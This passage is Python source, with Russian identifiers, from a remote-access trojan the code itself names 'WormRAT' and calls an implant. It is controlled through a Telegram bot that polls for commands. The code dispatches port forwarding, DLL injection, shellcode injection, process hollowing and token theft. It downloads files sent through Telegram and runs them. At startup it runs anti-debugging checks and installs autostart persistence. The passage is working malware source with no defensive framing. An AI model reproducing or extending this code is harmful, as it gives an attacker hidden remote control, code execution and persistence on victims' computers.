    if ожидание == "port_forward":
        части = текст.split("|")
        if len(части) < 2:
            tg_отправить("❌ Формат: локальный_порт|хост:порт", rkb_сеть())
            return
        tg_отправить(port_forward_start(части[0].strip(), части[1].strip()), rkb_сеть())
        return
    if ожидание == "inject_dll":
        части = текст.split("|")
        if len(части) < 2:
            tg_отправить("❌ Формат: pid|путь_к_dll", rkb_стелс())
            return
        tg_отправить(inject_dll(части[0].strip(), части[1].strip()), rkb_стелс())
        return
    if ожидание == "inject_shellcode":
        части = текст.split("|")
        if len(части) < 2:
            tg_отправить("❌ Формат: pid|shellcode_hex", rkb_стелс())
            return
        tg_отправить(inject_shellcode(части[0].strip(), части[1].strip()), rkb_стелс())
        return
    if ожидание == "hollow_process":
        части = текст.split("|")
        if len(части) < 2:
            tg_отправить("❌ Формат: target_exe|payload_exe", rkb_стелс())
            return
        tg_отправить(hollow_process(части[0].strip(), части[1].strip()), rkb_стелс())
        return
    if ожидание == "steal_token":
        tg_отправить(steal_token(текст.strip()), rkb_стелс())
        return

    tg_отправить("❔ Не понял. /start — меню", rkb_главная())

# ============================================================
# ЗАГРУЗКА ФАЙЛА
# ============================================================
def обработать_документ(doc):
    ожидание = СОСТОЯНИЕ.get("ожидание")
    if ожидание not in ("upload_file", "upload_run", "play_audio"):
        tg_отправить("❔ Сейчас не жду файл. Нажми «Загрузить» и укажи путь.", rkb_главная())
        return
    file_id = doc.get("file_id")
    r = _tg_вызов("getFile", {"file_id": file_id})
    if not r.get("ok"):
        tg_отправить("❌ Не удалось получить файл", rkb_главная())
        return
    file_path = r["result"]["file_path"]
    url = f"https://api.telegram.org/file/bot{ТОКЕН}/{file_path}"
    try:
        данные = urllib.request.urlopen(url, timeout=60, context=_SSL_CTX).read()
    except Exception as e:
        tg_отправить(f"❌ Ошибка скачивания: {html.escape(str(e))}", rkb_главная())
        return

    имя = doc.get("file_name") or f"file_{int(time.time())}.bin"

    if ожидание == "play_audio":
        res = проиграть_аудио(данные, имя)
        СОСТОЯНИЕ["ожидание"] = None
        tg_отправить(f"<pre>{html.escape(res)}</pre>", rkb_эффекты())
        return

    if ожидание == "upload_run":
        res = загрузить_и_запустить(данные, имя)
        СОСТОЯНИЕ["ожидание"] = None
        tg_отправить(f"<pre>{html.escape(res)}</pre>", rkb_файлы())
        return

    цель = СОСТОЯНИЕ.get("путь_загрузки")
    if not цель:
        цель = os.path.join(папка_загрузок(), имя)
    res = загрузить_файл(цель, данные)
    СОСТОЯНИЕ["путь_загрузки"] = None
    СОСТОЯНИЕ["ожидание"] = None
    tg_отправить(f"⬆️ {html.escape(res)} → {html.escape(цель)}", rkb_файлы())

# ============================================================
# ОПРОС TELEGRAM
# ============================================================
def _файл_offset():
    return os.path.join(_папка_данных(), "worm_offset.txt")

def _загрузить_offset():
    try:
        with open(_файл_offset(), "r", encoding="utf-8") as f:
            return int(f.read().strip())
    except Exception:
        return 0

def _сохранить_offset(offset):
    try:
        with open(_файл_offset(), "w", encoding="utf-8") as f:
            f.write(str(offset))
    except Exception:
        pass

def цикл_опроса():
    offset = _загрузить_offset()
    while True:
        try:
            r = _tg_вызов("getUpdates", {
                "offset": offset + 1,
                "timeout": ТАЙМАУТ_ОПРОСА,
                "allowed_updates": json.dumps(["message", "callback_query"]),
            })
            if not r.get("ok"):
                time.sleep(2)
                continue
            for upd in r.get("result", []):
                offset = max(offset, upd.get("update_id", 0))
                _сохранить_offset(offset)
                if "callback_query" in upd:
                    try:
                        tg_ответ_на_кнопку(upd["callback_query"].get("id"))
                    except Exception:
                        pass
                elif "message" in upd:
                    msg = upd["message"]
                    if "document" in msg:
                        try:
                            обработать_документ(msg["document"])
                        except Exception as e:
                            лог(f"документ: {e}")
                        continue
                    if "audio" in msg:
                        a = msg["audio"]
                        mime = a.get("mime_type", "")
                        if "mpeg" in mime or "mp3" in mime:
                            расширение = ".mp3"
                        elif "ogg" in mime or "opus" in mime:
                            расширение = ".ogg"
                        elif "wav" in mime:
                            расширение = ".wav"
                        elif "flac" in mime:
                            расширение = ".flac"
                        elif "mp4" in mime or "m4a" in mime:
                            расширение = ".m4a"
                        else:
                            расширение = ".bin"
                        a["file_name"] = a.get("file_name") or f"audio_{int(time.time())}{расширение}"
                        try:
                            обработать_документ(a)
                        except Exception as e:
                            лог(f"аудио: {e}")
                        continue
                    if "voice" in msg:
                        v = msg["voice"]
                        v["file_name"] = v.get("file_name") or f"voice_{int(time.time())}.ogg"
                        try:
                            обработать_документ(v)
                        except Exception as e:
                            лог(f"голосовое: {e}")
                        continue
                    текст = msg.get("text", "")
                    if текст == "/start":
                        tg_отправить("🐛 <b>WormRAT</b>\nВыбери раздел:", rkb_главная())
                    elif текст:
                        try:
                            обработать_текст(текст)
                        except Exception as e:
                            лог(f"текст: {e}")
        except Exception as e:
            лог(f"опрос: {e}")
            time.sleep(3)

# ============================================================
# ЗАПУСК
# ============================================================
def main():
    _анти_отладка()
    _уведомить_старт()
    tg_отправить("🟢 <b>Имплант запущен</b>\n/start — меню", rkb_главная())
    try:
        автозапуск()
    except Exception:
        pass
    цикл_опроса()

if __name__ == "__main__":
    main()
